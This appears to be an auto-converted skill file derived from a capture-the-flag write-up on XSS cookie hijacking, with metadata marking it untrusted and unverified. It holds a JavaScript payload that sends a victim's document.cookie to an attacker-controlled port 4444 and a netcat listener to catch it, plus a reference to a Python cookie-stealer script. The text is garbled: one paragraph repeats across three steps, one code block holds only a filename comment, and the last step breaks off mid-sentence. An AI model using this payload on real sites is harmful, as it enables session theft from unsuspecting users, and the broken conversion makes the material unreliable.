---
id: challenge-cookie-hijacking-e42540
name: cookie hijacking
description: In your local machine, create the payload for grabbing the cookie when the other user will access your machine. Create the JavaScript code to force users to access your machine which shows the victim's cookie value. POST request with this JavaScript code to the target web page. Open listner in your local machine and wait for the other users will access the target web page.
category: pwn
triggers: [cookie hijacking, general, unknown, cookie, hijacking]
tools: [netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-b4ae9a5d6421
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# cookie hijacking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-b4ae9a5d6421.json` (`TECH-CF620510111C6710`)
**Source validation:** `imported`

## When to use

- cookie hijacking
- general
- Unknown

## Steps

### 1. PHP Cookie Grabbing with XSS

In your local machine, create the payload for grabbing the cookie when the other user will access your machine. Create the JavaScript code to force users to access your machine which shows the victim's cookie value. POST request with this JavaScript code to the target web page. Open listner in your local machine and wait for the other users will access the target web page.

```bash
// steal_cookie.php
```

**Expected:** shows the victim's cookie value.

### 2. PHP Cookie Grabbing with XSS (command 2)

In your local machine, create the payload for grabbing the cookie when the other user will access your machine. Create the JavaScript code to force users to access your machine which shows the victim's cookie value. POST request with this JavaScript code to the target web page. Open listner in your local machine and wait for the other users will access the target web page.

```bash
document.location = 'http://:4444/steal_cookie.php?cookie='+document.cookie
```

**Expected:** shows the victim's cookie value.

### 3. PHP Cookie Grabbing with XSS (command 3)

In your local machine, create the payload for grabbing the cookie when the other user will access your machine. Create the JavaScript code to force users to access your machine which shows the victim's cookie value. POST request with this JavaScript code to the target web page. Open listner in your local machine and wait for the other users will access the target web page.

```bash
nc -lvnp 4444
```

**Expected:** shows the victim's cookie value.

### 4. Python Cookie Stealer with XSS

This script is useful to steal Cookie. To start web server, execute the Python script as below. Then inject our XSS to steal Cookie via our web server. For instance,

```bash
python2 XSS-cookie-stealer.py
```

### 5. Python Cookie Stealer with XSS (command 2)

This script is useful to steal Cookie. To start web server, execute the Python script as below. Then inject our XSS to steal Cookie via our web server. For instance, Documented artifact:

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
